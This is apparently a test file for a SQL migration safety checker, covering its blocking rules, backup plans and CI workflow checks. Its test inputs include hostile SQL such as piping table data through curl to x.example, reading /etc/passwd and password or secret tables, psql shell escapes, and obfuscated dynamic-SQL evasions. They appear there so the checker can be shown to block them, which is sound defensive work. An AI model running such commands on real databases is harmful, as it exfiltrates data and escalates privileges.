// 测试库迁移第二道检查（tools/staging_migrate_check.mjs，#95）：每条规则一个「会拦」和一个「不拦」；再用仓库里真实的迁移核对没有误伤
import fs from 'fs'; import path from 'path'; import { fileURLToPath } from 'url';
import os from 'os';
import { execFileSync, spawnSync } from 'child_process';
import { check, checkFile, stripComments, lex, additiveIssues, irreversibleIssues, backupPlan, batchPlan, autoProdDecision, MIG_NAME, definedFunctions, overwriteIssues } from '../../tools/staging_migrate_check.mjs';
import { cleanGitEnv } from '../lib/git_env.mjs';
let pass = 0, fail = 0; const T = (n, ok, x) => { ok ? pass++ : fail++; if (!ok) console.log('FAIL ' + n + (x !== undefined ? ' ' + JSON.stringify(x) : '')) };
const DIR = process.argv[2] || path.join(path.dirname(fileURLToPath(import.meta.url)), '..', '..');
const rules = sql => [...new Set(check(sql).map(x => x.rule))];
const blocks = (n, sql, rule) => T(`拦：${n}`, rules(sql).includes(rule), rules(sql));
const passes = (n, sql) => T(`不拦：${n}`, check(sql).length === 0, check(sql));

// —— 正常迁移（本仓库常见写法）
passes('加表 / 加列 / 索引 / 函数 / 行级安全 / 授权给 nbq_ 角色', `create table if not exists t (id uuid primary key, user_id uuid);
alter table t enable row level security; drop policy if exists p on t; create policy p on t to nbq_user using (user_id = nbq_uid());
create or replace function f() returns int language plpgsql security definer set search_path = public as $$ begin perform 1; return 1; end $$;
revoke execute on function f() from public, nbq_viewer; grant execute on function f() to nbq_user, nbq_service;
grant select, insert on t to nbq_service; insert into schema_migrations(version) values ('20261201_x') on conflict do nothing;`);
passes('注释里提到危险词不算', `-- 以后可能要 create role、copy ... to、auth.users、execute format\n/* drop schema x; grant nbq_admin to nbq_user; */ select 1;`);
passes('事件名 share_copy_link、函数名 nbq_execute_x 不算', `insert into e(n) values ('share_copy_link'); select nbq_execute_x();`);

// —— 每条规则
blocks('audit-allow', `-- audit-allow: 清理旧数据\ndelete from t;`, 'audit-allow');
blocks('建角色', `create role evil login password 'x';`, '角色');
blocks('改角色', `alter role nbq_user superuser;`, '角色');
blocks('切换身份', `set local role nbq_admin;`, '切换身份');
blocks('session authorization', `set session authorization postgres;`, '切换身份');
blocks('改所有者', `alter table t owner to evil;`, '所有者');
blocks('默认权限', `alter default privileges grant all on tables to public;`, '所有者');
blocks('copy 到程序', `copy t to program 'curl -d @- x.example';`, '读写文件');
blocks('读服务器文件', `select pg_read_file('/etc/passwd');`, '读写文件');
blocks('pg_net 外联', `select net.http_post('https://x.example', '{}');`, '外联');
blocks('dblink', `select * from dblink('host=x', 'select 1') as t(a int);`, '外联');
blocks('读登录用户表', `select phone from auth.users;`, '内部 schema');
blocks('读密钥库', `select * from vault.decrypted_secrets;`, '内部 schema');
blocks('函数体里藏着读 auth', `do $$ begin perform (select count(*) from auth.users); end $$;`, '内部 schema');
blocks('建扩展', `create extension if not exists http;`, '扩展与库级');
blocks('改库设置', `alter database postgres set log_statement = 'none';`, '扩展与库级');
blocks('删 schema', `drop schema public cascade;`, '扩展与库级');
blocks('动态 SQL：format', `do $$ begin execute format('drop table %I', 't'); end $$;`, '动态 SQL');
blocks('动态 SQL：拼字符串', `do $$ declare q text := 'x'; begin execute q || ';'; end $$;`, '动态 SQL');
blocks('动态 SQL：字面量', `do $$ begin execute 'select 1'; end $$;`, '动态 SQL');
blocks('关行级安全', `alter table users disable row level security;`, '关闭行级安全');
blocks('授权给 public', `grant select on users to public;`, '权限');
blocks('授权给 Supabase 角色', `grant select on users to anon, authenticated;`, '权限');
blocks('角色成员提权', `grant nbq_admin to nbq_user;`, '权限');
blocks('with grant option', `grant select on t to nbq_user with grant option;`, '权限');
// —— #95 独立复核（11-09）补的：每条对修复前的版本会红
blocks('元命令 \\! 执行 shell', `select 1;\n\\! id\n`, '元命令');
blocks('元命令 \\i 读文件', `\\i /etc/passwd`, '元命令');
blocks('元命令 \\gexec', `select 'drop table t' \\gexec`, '元命令');
blocks('元命令 \\o 管道', `\\o |curl -d @- x.example\nselect 1;`, '元命令');
blocks('元命令藏在 E 字符串之后（词法对齐）', `select E'\\'';\n\\! id\n`, '元命令');
passes('字符串 / $$ 体里的反斜杠不算元命令', `select '\\d+'; do $$ begin perform 1 where 'a' ~ '\\w'; end $$;`);
blocks('带引号的内部 schema', `select * from "auth"."users";`, '内部 schema');
blocks('带空格的内部 schema', `select * from auth . users;`, '内部 schema');
blocks('改系统表', `update pg_catalog.pg_proc set prosecdef = true;`, '系统表');
blocks('读口令表', `do $$ begin perform (select rolpassword from pg_authid limit 1); end $$;`, '系统表');
blocks('set_config 切身份', `select set_config('role', 'postgres', false);`, '改服务器设置');
blocks('pg_reload_conf', `select pg_reload_conf();`, '改服务器设置');
blocks('query_to_xml 执行字符串', `select query_to_xml('select * from x', true, false, '');`, '执行字符串 SQL');
blocks('建订阅', `create subscription s connection 'host=x' publication p;`, '库级对象');
blocks('事件触发器', `create event trigger e on ddl_command_start execute function f();`, '库级对象');
blocks('drop owned', `drop owned by nbq_user;`, '库级对象');
blocks('reassign owned', `reassign owned by nbq_user to evil;`, '库级对象');
blocks('security label', `security label on table t is 'x';`, '库级对象');
blocks('非 sql / plpgsql 语言', `create function f() returns int language plpython3u as $$ return 1 $$;`, '函数语言');
blocks('concurrently 不能进事务', `create index concurrently i on t(a);`, '不能进事务');
blocks('白名单外：set', `set statement_timeout = 0;`, '白名单外');
blocks('白名单外：lock / call', `lock table t; call p();`, '白名单外');
passes('begin … commit 包着的普通迁移', `begin;\ncreate table if not exists t (id int);\ncommit;`);
T('lex 保留行数（含嵌套注释、E 字符串）', lex(`a /* x /* y */\n z */ b\nE'\\'\n'`, { strings: true, bodies: true }).split('\n').length === 4);
T('行号指向命中的那一行', (check(`select 1;\n\nselect * from auth.users;`)[0] || {}).line === 3, check(`select 1;\n\nselect * from auth.users;`));
T('去注释后行数不变', stripComments(`a -- x\n/* y\nz */ b\n'--不是注释'`).split('\n').length === 4 && stripComments(`'--不是注释'`).includes('--不是注释'));

// —— 11-10 再查（协作者只读会话，本机 PG16 实测都「检查通过 + 执行成功」）：每条对修复前的版本都是红的
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'nbq-smc-')), fileRules = (name, data, link) => { const f = path.join(tmp, name); if (link) fs.symlinkSync(link, f); else fs.writeFileSync(f, data); return [...new Set(checkFile(f).map(x => x.rule))] };
T('拦：含 NUL（bash $(cat) 会丢掉，检查和执行看到的不同）', fileRules('nul.sql', Buffer.from('/* *\0/ create role evil1; -- */\nselect 1;\n')).includes('文件'));
T('拦：含 \\r', fileRules('cr.sql', 'select 1;\r\n').includes('文件'));
T('拦：非法 UTF-8', fileRules('bad.sql', Buffer.from([0x73, 0x65, 0x6c, 0xff, 0x3b])).includes('文件'));
T('拦：软链接', fileRules('link.sql', null, path.join(tmp, 'cr.sql')).includes('文件'));
T('不拦：普通 UTF-8 文件（含中文注释）', fileRules('ok.sql', '-- 加一列\nalter table t add column if not exists x int;\n').length === 0);
fs.rmSync(tmp, { recursive: true, force: true });
blocks('a$e\'\\\' 不是 E 字符串（$ 是标识符的一部分）', "create type public.a$e as enum ('\\');\nselect public.a$e'\\'; -- '/*\ncreate role evil29;\n-- */", '角色');
blocks('非 ASCII 的 dollar tag', "select $é$ ' $é$; create role evil; -- '", '角色');
blocks('execute concat(...)', "do $$ begin execute concat('cre','ate role x'); end $$;", '动态 SQL');
blocks("execute e'\\x65…'", "do $$ begin execute e'cr\\x65ate role x'; end $$;", '动态 SQL');
blocks('open c for execute', "do $$ declare c refcursor; begin open c for execute concat('se','lect 1'); end $$;", '动态 SQL');
blocks('set local search_path = auth', "do $$ begin set local search_path = auth; update users set role = 'x'; end $$;", 'search_path');
blocks('函数 set search_path = auth', "create function f() returns void language sql set search_path = auth as $$ update users set x = 1 $$;", 'search_path');
blocks('带引号的函数名 "set_config"(', `do $$ begin perform "set_config"('role', 'postgres', true); end $$;`, '带引号的标识符');
blocks(`U&"!0061uth" UESCAPE '!'.users`, `update U&"!0061uth" UESCAPE '!'.users set x = 1;`, '带引号的标识符');
blocks('grant … in schema auth', 'grant all on all tables in schema auth to nbq_api;', '改 schema');
blocks('alter table … set schema auth', 'alter table t set schema auth;', '改 schema');
blocks('中间的 commit（-1 失效，前半截留下）', 'begin;\ncreate table a (id int);\ncommit;\ncreate table b (id int);', '事务控制');
blocks('revoke … on schema public', 'revoke all on schema public from nbq_api, public;', '改 schema');
blocks('revoke 角色 from 角色', 'revoke nbq_user from nbq_x;', '权限');
blocks('do 块里的 create rule', 'do $$ begin create rule r as on insert to t do instead nothing; end $$;', '规则 / 锁');
blocks('do 块里的 lock', 'do $$ begin lock t in access exclusive mode; end $$;', '规则 / 锁');
blocks('language "c"（带引号）', `create function f() returns int language "c" as 'x', 'y';`, '函数语言');
passes('触发器的 execute function、grant / revoke execute、search_path = public, pg_temp', `create trigger tg after insert on t for each row execute function f();
revoke execute on function f() from public, anon; grant select, execute on function f() to nbq_user;
create or replace function g() returns int language sql set search_path = public, pg_temp as $$ select 1 $$;`);
passes('字符串里的 JSON 双引号不算标识符', `update users set p = '{"a":true}'::jsonb where p = '{"b":1}'::jsonb;`);

// —— 正式库自动执行的纯新增口径（#614）
const PRIOR = `create table if not exists users (id uuid); create view v_contacts as select 1; create or replace function old_f() returns int language sql as $$ select 1 $$;`;
const auto = (n, sql) => T(`自动：${n}`, additiveIssues(sql, PRIOR).length === 0, additiveIssues(sql, PRIOR));
const manual = (n, sql) => T(`手动：${n}`, additiveIssues(sql, PRIOR).length > 0);
const REC = `insert into schema_migrations(version) values ('20261209_x') on conflict do nothing;`;
auto('新表 + RLS + 策略 + 授权 + 索引 + 记录', `create table if not exists t (id uuid primary key, u uuid references users(id));
alter table t enable row level security; create policy p on t to nbq_user using (true); grant select, insert on t to nbq_service;
create index if not exists t_u on t (u); ${REC}`);
auto('旧表加可空列 / 带常量默认值的列', `alter table users add column if not exists a text, add column if not exists b int not null default 0, add column if not exists c timestamptz default now();`);
auto('新函数（security definer 且收回 public）', `create or replace function new_f() returns int language sql security definer set search_path = public as $$ select 1 $$;
revoke execute on function new_f() from public; grant execute on function new_f() to nbq_user;`);
manual('替换旧函数', `create or replace function old_f() returns int language sql as $$ select 2 $$;`);
manual('security definer 没收回 public', `create function new_f() returns int language sql security definer set search_path = public as $$ select 1 $$;`);
manual('同名旧表上改权限', `create table if not exists users (id uuid); grant select on users to nbq_user;`);
manual('给旧表授权', `grant select on users to nbq_user;`);
manual('一次授权多个对象', `create table if not exists t (id int); grant select on t, users to nbq_user;`);
manual('给旧表加策略', `create policy p on users to nbq_user using (true);`);
manual('非空列没有默认值', `alter table users add column if not exists a text not null;`);
manual('默认值调函数', `alter table users add column if not exists a int default old_f();`);
manual('加列带约束', `alter table users add column if not exists a uuid references users(id);`);
manual('加列之外的改动', `alter table users add column if not exists a int, drop column id;`);
manual('改数据', `update users set id = id;`);
manual('select 调函数', `select old_f();`);
manual('do 块', `do $$ begin delete from users; end $$;`);
manual('触发器', `create trigger tg after insert on users for each row execute function old_f();`);
manual('唯一索引', `create unique index if not exists u on users (id);`);
manual('记录语句里夹函数', `insert into schema_migrations(version) values (old_f());`);
manual('删表', `drop table users;`);

// 独立复核 0c19ff1 的反例
manual('建表接 as select', `create table if not exists t(x) as select old_f();`);
manual('建表接 with 删数据', `create table if not exists t(x) as with d as (delete from users returning id) select id from d;`);
for (const [name, sql] of [['列清单', 'create table t2(id, nick) as with d as (delete from users returning *) select * from d;'],
  ['with 选项', 'create table t3 with (fillfactor=70) as with d as (delete from users returning *) select * from d;'],
  ['查询套括号', 'create table t4 (id) as (with d as (delete from users returning id) select id from d);'],
  ['unlogged', 'create unlogged table t5 (id) as with d as (delete from users returning id) select id from d;']]) {
  const issues = irreversibleIssues(sql), p = batchPlan([sql], issues);
  T(`建表接删数据（${name}）→ 整库备份`, p.all === true, JSON.stringify(p)) }
{ // 12-24：参数全字面量的 map_import 导入不触发整库备份（二期 5 处改免费卡在整库备份 196MB）；重定义 map_import、或混了别的调用仍照旧
  const imp = `select map_import('court', 'osm', 'council 2026-12-24 fee', '[{"refs":["osm:way/1"],"name":"J.K Grant Reserve","why":["https://x.vic.gov.au/Things-to-do"],"tier":"A","attrs":{"fee":"free"}}]'::jsonb);\ninsert into schema_migrations(version) values ('20270162_x') on conflict do nothing;`;
  const p1 = batchPlan([imp], irreversibleIssues(imp));
  T('字面量 map_import 导入：不备份（不记 calls、不点表）', !p1.all && !p1.tables.length && !(p1.calls || []).includes('map_import'), JSON.stringify(p1));
  const redef = 'create or replace function map_import(a text, b text, c text, d jsonb) returns jsonb language sql security definer set search_path = public as $$ select 1 $$;\nrevoke all on function map_import(text, text, text, jsonb) from public;\n' + imp;
  T('本批重定义 map_import → 照旧要备份（整库或库端核对）', (p => p.all || (p.calls || []).includes('map_import'))(batchPlan([redef], irreversibleIssues(redef))));
  const mixed = `select map_import('court', 'osm', 'x', '[]'::jsonb), wipe();`;
  T('map_import 和别的函数写在一句 → 照旧要备份（整库或库端核对）', (p => p.all || (p.calls || []).includes('map_import'))(batchPlan([mixed], irreversibleIssues(mixed))));
  const dyn = `select map_import('court', 'osm', 'x', (select jsonb_agg(x) from t)::jsonb);`;
  T('参数不是字面量的 map_import → 照旧要备份（整库或库端核对）', (p => p.all || (p.calls || []).includes('map_import'))(batchPlan([dyn], irreversibleIssues(dyn)))) }
T('带列清单的建表里调函数也记进 calls', (batchPlan(['create table t(a) as select wipe()'], []).calls || []).includes('wipe'));
T('生成列不算建表接查询', irreversibleIssues('create table g (a int, b int generated always as (a * 2) stored, c text default cast(1 as text));').length === 0);
manual('inherits', `create table if not exists t (x int) inherits (users);`);
manual('同名旧视图', `create table if not exists v_contacts(a int); grant select on v_contacts to nbq_user;`);
manual('重载只收回一个', `create function n() returns int language sql security definer set search_path = public as $$ select 1 $$;
create function n(a int) returns int language sql security definer set search_path = public as $$ select 1 $$; revoke execute on function n() from public;`);
manual('security definer 缺 search_path', `create function n() returns int language sql security definer as $$ select 1 $$; revoke execute on function n() from public;`);
for (const t of ['smallserial', 'serial4', 'serial8']) manual(t, `alter table users add column if not exists a ${t};`);
manual('表达式索引', `create index if not exists i on users ((old_f()));`);
manual('带 where 的索引', `create index if not exists i on users (id) where old_f() > 0;`);

manual('名字里带空格点：授权', `create table if not exists public(a int); grant select on public . users to nbq_user;`);
manual('名字里带空格点：策略', `create table if not exists public(a int); create policy p on public . users to nbq_user using (true);`);
manual('名字里夹注释', `create table if not exists public(a int); grant select on public/**/./**/users to nbq_user;`);

// —— 合并后正式库要不要动（12-11）
const dec = (added, prod, o = {}) => autoProdDecision({ changes: added.map(f => typeof f === 'string' ? { status: 'A', file: f } : f), all: o.all || [], prod: new Set(prod), issuesOf: o.issuesOf || (() => []), final: o.final });
const NOT_ADD = () => [{ rule: '非纯新增', why: 'x' }], A = '20261210_a.sql', OLD = '20261209_old.sql';
const is = (n, r, action, re) => T(`合并后：${n}`, r.action === action && (!re || re.test(r.reasons.join())), r);
is('记过了就跳过，哪怕不是纯新增（12-11 #106）', dec([A], ['20261210_a'], { issuesOf: NOT_ADD }), 'skip');
is('没记且纯新增 → 执行', dec([A], ['x']), 'run');
is('没记且不是纯新增 → 人处理', dec([A], ['x'], { issuesOf: NOT_ADD }), 'manual', /非纯新增/);
const mix = dec([A, '20261211_b.sql'], ['20261210_a'], { issuesOf: f => f === A ? NOT_ADD() : [] });
T('合并后：一个记过（不纯新增）+ 一个没记（纯新增）→ 只执行没记的', mix.action === 'run' && mix.pending.join() === '20261211_b.sql', mix);
is('改已有迁移', dec([{ status: 'M', file: A }], ['20261210_a']), 'manual', /改动或删除/);
is('文件名不合规', dec(['bad.sql'], ['x']), 'manual', /文件名/);
is('没有迁移改动', dec([], ['x'], { all: [OLD] }), 'skip');
is('这次的记过了，但更早的漏了', dec([A], ['20261210_a'], { all: [OLD, A] }), 'manual', /更早的 20261209_old/);
is('还要执行时，更早的漏了先不拦（前一个运行可能在等审批）', dec([A], ['x'], { all: [OLD, A] }), 'run');
is('拿到锁以后更早的漏了要拦', dec([A], ['x'], { all: [OLD, A], final: true }), 'manual', /更早的/);
is('本次要执行的不算「更早漏的」（否则自己拦自己）', dec([A], ['x'], { all: [A], final: true }), 'run');
is('2027 年的迁移照常认', dec(['20270105_c.sql'], ['x']), 'run');
is('2027 年漏掉的也查得出', dec([A], ['20261210_a'], { all: ['20270101_d.sql'] }), 'manual', /20270101_d/);

// 命令行 + 真 git 仓库：用 12-11 那次的情形走一遍
const repo = fs.mkdtempSync(path.join(os.tmpdir(), 'autoprod-'));
const git = (...a) => execFileSync('git', ['-c', 'user.email=t@t', '-c', 'user.name=t', '-c', 'commit.gpgsign=false', '-c', 'core.hooksPath=/dev/null', ...a], { cwd: repo, encoding: 'utf8', env: cleanGitEnv() }).trim();
const put = (f, s) => { fs.mkdirSync(path.dirname(path.join(repo, f)), { recursive: true }); fs.writeFileSync(path.join(repo, f), s) };
git('init', '-q'); put('schema.sql', PRIOR); put('server/migrations/20261001_base.sql', 'select 1;\n'); git('add', '-A'); git('commit', '-qm', 'a'); const before = git('rev-parse', 'HEAD');
put('server/migrations/20261210_w.sql', 'create table if not exists w (a int);\ndrop policy if exists p on w;\n'); git('add', '-A'); git('commit', '-qm', 'b');
const cli = (prod, b = before) => { put('.prod', prod); put('.out', ''); put('.gh', ''); const r = spawnSync('node', [path.join(DIR, 'tools/staging_migrate_check.mjs'), '--auto-prod', `--before=${b}`, '--prod=.prod', '--out=.files'], { cwd: repo, encoding: 'utf8', env: { ...cleanGitEnv(), GITHUB_OUTPUT: path.join(repo, '.gh'), GITHUB_STEP_SUMMARY: path.join(repo, '.out') } }); return { code: r.status, log: r.stdout, out: fs.readFileSync(path.join(repo, '.gh'), 'utf8').trim() } };
let r = cli('20261001_base\n20261210_w\n'); T('命令行：已记过 → 退出 0、action=skip', r.code === 0 && r.out === 'action=skip', r);
r = cli('20261001_base\n'); T('命令行：没记且不是纯新增 → 退出 1、写出具体语句和补救办法', r.code === 1 && r.out === 'action=manual' && /drop policy if exists p on w/.test(r.log) && /SQL Editor/.test(r.log), r);
r = cli(''); T('命令行：读到 0 条记录 → 退出 2，不当成都没执行过', r.code === 2 && !r.out, r);
r = cli('20261001_base\n', '0'.repeat(40)); T('命令行：找不到推送前的提交 → 退出 2', r.code === 2 && !r.out, r);
fs.rmSync(repo, { recursive: true, force: true });

// 工作流接线：判断作业不进要审批的环境、只读；只有 run 才进 production-migrate；文件名不写死年份
const YML = fs.readFileSync(path.join(DIR, '.github/workflows/staging-migrate.yml'), 'utf8');
const job = n => (YML.split(new RegExp(`^  ${n}:\\n`, 'm'))[1] || '').split(/^  (?:[a-z-]+:|# -)/m)[0];
const chk = job('prod-check'), auto2 = job('auto-prod');
T('prod-check 在不要审批的 production 环境', /^    environment: production(\s|$)/m.test(chk));
T('prod-check 对库只有一条 select', chk.split('\n').filter(l => /\bpsql "/.test(l)).length === 1 && /-c "select version from schema_migrations"/.test(chk));
T('auto-prod 只在 action=run 时跑', /if: github\.event_name == 'push' && needs\.prod-check\.outputs\.action == 'run'/.test(auto2) && /environment: production-migrate/.test(auto2));
T('auto-prod 执行前 --final 再判一次', /--auto-prod --final/.test(auto2) && auto2.indexOf('--auto-prod') < auto2.indexOf('-- auto-prod: $f'));
T('手动只读核对（target=check）：不跑测试库作业、不进要审批的环境', /options: \[staging, production, check[,\]]/.test(YML) && /inputs\.target == 'staging'/.test(job('migrate')) && /inputs\.target == 'check'/.test(chk));
// 12-23 执行前备份的演练（target=backup-drill / backup-rls）：演练只碰测试库；正式库只读事务，用 apply 同一个环境的账号
{ const dr = job('backup-drill'), rl = job('backup-rls');
  T('backup-drill 只在 target=backup-drill 跑、只进 staging 环境、不碰正式库连接串', /inputs\.target == 'backup-drill'/.test(dr) && /^    environment: staging$/m.test(dr) && !/NBQ_DB_URL_PROD/.test(dr) && /migrate_backup\.mjs --drill/.test(dr));
  T('backup-rls 只跑 --rls-check（只读），正式库用 production-migrate 的账号', /inputs\.target == 'backup-rls'/.test(rl) && /env: production-migrate/.test(rl) && /--rls-check=/.test(rl) && !/--drill|psql "/.test(rl));
  T('新增的两个 target 不会让 migrate / plan / prod-check 跑', !/backup-/.test(job('migrate').split('\n').find(l => /^    if:/.test(l)) || '') && !/backup-/.test(chk.split('\n').find(l => /^    if:/.test(l)) || '') && !/backup-/.test(job('plan').split('\n').find(l => /^    if:/.test(l)) || '')); }
// #1264 独立复核补的两处（变异存活）：去掉任一保护，上面的断言原来都还是绿的
T('auto-prod 执行每个文件前要求测试库已记录', /grep -qxF "\$\{f%\.sql\}" \/tmp\/stg\.txt \|\| \{[^}]*exit 1/.test(auto2));
T('测试库迁移失败时 prod-check 仍要跑（好 @ 人）', /if: \$\{\{ !cancelled\(\) && /.test(chk));
T('工作流里迁移文件名不写死年份', !/2026\[0-9\]|2026\*/.test(YML));
// 12-18（ADR 0012 补充 10）：正式库手动运行同一次先跑本分支的测试库迁移，apply 等它绿（上周 4 次正式库失败是没先跑测试库）
T('target=production 时 migrate（测试库）也跑', /inputs\.target == 'production'/.test(job('migrate').split('\n').find(l => /^    if:/.test(l)) || ''));
T('apply 依赖 migrate：测试库红了正式库不执行', /^    needs: \[plan, migrate\]/m.test(job('apply')) && /needs\.migrate\.result == 'success'/.test(job('apply')));
// 12-22（所有者「不需要人工 approve，一定要做到自动化流程」）：没有 approve 作业了；撤不回 / 改写数据 → apply 执行前先自动备份，备份失败就不执行
const plan2 = job('plan'), apply2 = job('apply');
T('plan 仍用 --irreversible 列出撤不回的语句、用 --backup-plan 算要不要备份（不用纯新增口径）', /staging_migrate_check\.mjs --irreversible\b/.test(plan2) && /--backup-plan/.test(plan2) && !/--additive/.test(plan2));
T('没有 approve 作业、不进 production-migrate-manual、apply 不等人批', !/^  approve:/m.test(YML) && !/environment: production-migrate-manual/.test(YML) && /^    needs: \[plan, migrate\]/m.test(apply2) && !/approv/.test(apply2.split('\n').filter(l => /^    (needs|if):/.test(l)).join()));
{ const iB = apply2.indexOf('migrate_backup.mjs'), iE = apply2.indexOf('- name: 执行到正式库');
  T('apply：执行前用 todo 里的文件算备份计划并备份，在「执行到正式库」之前', iB > 0 && iE > iB && /xargs node tools\/staging_migrate_check\.mjs --backup-plan/.test(apply2.slice(0, iE)) && /\/tmp\/todo\.txt/.test(apply2.slice(apply2.indexOf('执行前自动备份'), iE)));
  T('apply：备份失败就退出（迁移不执行）', /psql "\$PROD"[^\n]*-1 -f \/tmp\/backup\.sql[^\n]*\|\| \{[^}]*exit 1/.test(apply2) && /migrate_backup\.mjs[^\n]*\|\| \{[^}]*exit 1/.test(apply2)) }
// 备份计划：点得出表名就只备份这些表，点不出就整个 public
// —— 对抗用例（复盘 S3）：静态判定是执行前仅剩的闸门之一。want = 'block'（安全检查拦下）/ 'all'（整库备份）/ 表名 / 'none'（不用备份）/ '?f'（交给库里核对函数 f）
{ const got = sql => { const c = check(sql); if (c.length) return 'block';
    const p = batchPlan([sql], irreversibleIssues(sql)); return p.all ? 'all' : [p.tables.join(), ...(p.calls || []).filter(f => f === 'job').map(f => '?' + f)].filter(Boolean).join(' ') || 'none' };
  for (const [sql, want] of [
    ['DELETE FROM Users;', 'users'], ['delete/*x*/from/*y*/users;', 'users'], ['delete from\n-- c\nusers;', 'users'], ['del/**/ete from users;', 'block'],
    ['delete from "users";', 'block'], ['Drop Table If Exists A, B Cascade;', 'a,b'], ['truncate a, public.b cascade;', 'block'], ['do $$ begin truncate a cascade; end $$;', 'a'],
    ['do $tag$ begin delete from users; end $tag$;', 'users'], ['do $$ begin if job() then null; end if; end $$;', '?job'], ['do $$ declare v int; begin v := job(); end $$;', '?job'],
    ['do $$ begin delete from o; merge into m using o on true when matched then delete; end $$;', 'all'],
    ['do $$ begin merge into m using o on m.id = o.id when not matched then insert values (o.id); end $$;', 'all'],
    ['merge into a using b on a.id = b.id when matched then delete;', 'block'],
    ['create table t as with d as (delete from users returning *) select * from d;', 'all'], ['create table t as with d as (update users set a = 1 returning *) select * from d;', 'all'],
    ['create table t as select job();', '?job'], ['insert into a(x) select x from job();', '?job'], ['create index i on a (job(x));', '?job'],
    ['alter table a add column d int default job();', '?job'], ['update a set b = 1 where job();', 'a ?job'],
    ["select setval('s', 1);", 'all'], ['with x as (select job()) select 1;', 'all'], ['drop sequence s cascade;', 'all'], ['alter type t drop attribute a;', 'all'],
    ['alter table a rename column b to c;', 'none'], ['alter table a rename to b;', 'none'], ["alter type t rename value 'a' to 'b';", 'none'],
    ['alter table a drop c;', 'a'], ['alter table if exists only a drop c cascade;', 'a'], ['alter table a drop column if exists c, add column d int;', 'a'],
    ['alter table a alter c type int;', 'a'], ['alter table a alter column c set data type int;', 'a'], ['alter table a drop constraint pk cascade;', 'none'],
    ['insert into a select 1; delete from b; drop view v;', 'b'], ['begin; delete from a; commit;', 'a'],
    ['explain analyze delete from a;', 'block'], ['copy a from stdin;', 'block'], ['drop owned by x;', 'block'], ['values (job());', 'block'], ['call p();', 'block'], ['refresh materialized view m;', 'block'],
  ]) { const g = got(sql); T('对抗：' + sql.replace(/\n/g, ' ').slice(0, 60) + ' → ' + want, g === want, g) } }

{ const bp = sql => backupPlan(irreversibleIssues(sql));
  T('备份计划：delete / 删列 / 删表 / update 点名', bp('delete from a where x; alter table b drop column c; drop table if exists d; update public.e set y = 1;').tables.join() === 'a,b,d,e');
  T('备份计划：insert … do update 只算目标表（不把 do update 的 set 当表）', bp('insert into a(id) values (1) on conflict (id) do update set id = 2;').tables.join() === 'a');
  T('备份计划：do 块里点名的 update / delete', bp('do $$ begin update a set x = 1; delete from b; end $$;').tables.join() === 'a,b');
  for (const [n, sql] of [['顶层 select 调函数', 'select job_x();'], ['do 块 perform', 'do $$ begin perform f(); end $$;'], ['删 schema', 'drop schema x;'], ['删类型', 'drop type t;']])
    T(`备份计划：${n} → 整个 public`, bp(sql).all, bp(sql));
  T('备份计划：能撤回的（替换函数）不用备份', irreversibleIssues('create or replace function f() returns int language sql as $$ select 1 $$;').length === 0) }


// —— 仓库里的真实迁移：被拦的只能是「角色 / 切换身份 / 权限」类（本来就该所有者手动执行）；断言规则，不写死文件名（#95 复核第 6 条）
const MIG = path.join(DIR, 'server/migrations'), files = fs.readdirSync(MIG).filter(f => MIG_NAME.test(f));
// —— 撤不回口径（12-19，所有者原话「撤不回的留人工批」）：丢数据 / 改写数据要批，能从 git 恢复的照常自动
const irr = (n, sql) => T(`撤不回要批：${n}`, irreversibleIssues(sql).some(x => !x.auto), irreversibleIssues(sql));
// 12-22（所有者「后续全部授权，改为自动化流程，不需要人工批准」）：只改写、不丢数据 = 自动执行，但 issue 要在（运行页 / PR 评论里列出）
const warn = (n, sql) => T(`改写数据自动执行（不要批、但要列出）：${n}`, irreversibleIssues(sql).length > 0 && irreversibleIssues(sql).every(x => x.auto), irreversibleIssues(sql));
const rev = (n, sql) => T(`能撤回不批：${n}`, irreversibleIssues(sql).length === 0, irreversibleIssues(sql));
rev('建表、加列、替换函数、删重建策略、grant / revoke、删函数、insert 不覆盖', `create table if not exists a (id int); alter table users add column if not exists b text;
create or replace function old_f() returns int language sql as $$ select 2 $$; drop policy if exists p on users; create policy p on users to nbq_service using (true);
grant select on users to nbq_service; revoke select on users from nbq_admin; drop function if exists g(int); drop index if exists i; drop trigger if exists tg on users;
alter table users drop constraint if exists c, alter column b set default 'x', alter column b drop not null; insert into a(id) values (1) on conflict do nothing;`);
rev('do 块只加约束（#1580 那种 if not exists 判断）', `do $$ begin if not exists (select 1 from pg_constraint where conname = 'c') then alter table users add constraint c check (true); end if; end $$;`);
// 12-22（所有者原话「往后这一类迁移，一定要改成自动，不要手动批」）：球场这类导入迁移（只调 map_import、参数全是字面量）不用批
const IMP = `select map_import('court', 'osm', 'osm 2026-12-21', '[{"refs":["osm:node/1"],"name":"O''Neil; delete"}]'::jsonb);`;
rev('map_import 数据导入', `${IMP}\ninsert into schema_migrations(version) values ('20270107_x') on conflict do nothing;`);
rev('真实的球场导入迁移', fs.readFileSync(path.join(DIR, 'server/migrations/20270107_courts_osm_20261221.sql'), 'utf8'));
// 12-23：球场名里的 Grant + 网址里的 to（J.K Grant Reserve … Things-to-do）曾被当成「grant … to」拦下（二期导入 #1801）
const IMP2 = `select map_import('court', 'osm', 'council 2026-12-23', '[{"name":"J.K Grant Reserve Tennis Courts","why":["https://www.hume.vic.gov.au/Things-to-do/x"]}]'::jsonb);`;
rev('map_import 数据里有 grant … to 字样（球场名 / 网址）', IMP2);
irr('map_import 数据放行，但同一文件别处真的 grant 角色 to 角色照拦', `${IMP2}\ngrant nbq_admin to nbq_user;`);
irr('不是 map_import 的 select，字符串里的 grant … to 照拦', `select other_fn('grant postgres to nbq_user');`);
irr('同一文件改了 map_import 再调（数据里有 grant）照拦', `create or replace function map_import(a text, b text, c text, d jsonb) returns int language sql as $$ select 1 $$;\n${IMP2}`);
irr('map_import 参数里调别的函数', `select map_import('court', 'osm', 'x', wipe()::jsonb);`);
irr('map_import 后面还带别的调用', `select map_import('court', 'osm', 'x', '[]'::jsonb), wipe();`);
irr('撤回导入（删数据）', `select map_import_undo(1);`);
irr('同一文件里改了 map_import 再调', `create or replace function map_import(a text, b text, c text, d jsonb) returns int language sql as $$ delete from users returning 1 $$;\n${IMP}`);
irr('导入之外还删数据', `${IMP} delete from users;`);
irr('删表', 'drop table if exists a;');
for (const o of ['type t', 'domain d', 'sequence s', 'materialized view m', 'schema x', 'extension e']) irr(`删 ${o.split(' ')[0]}`, `drop ${o};`);
irr('删列（带 column）', 'alter table users drop column if exists b;');
irr('删列（省略 column）', 'alter table users add column if not exists c text, drop b;');
irr('改列类型', 'alter table users alter column b type int using b::int;');
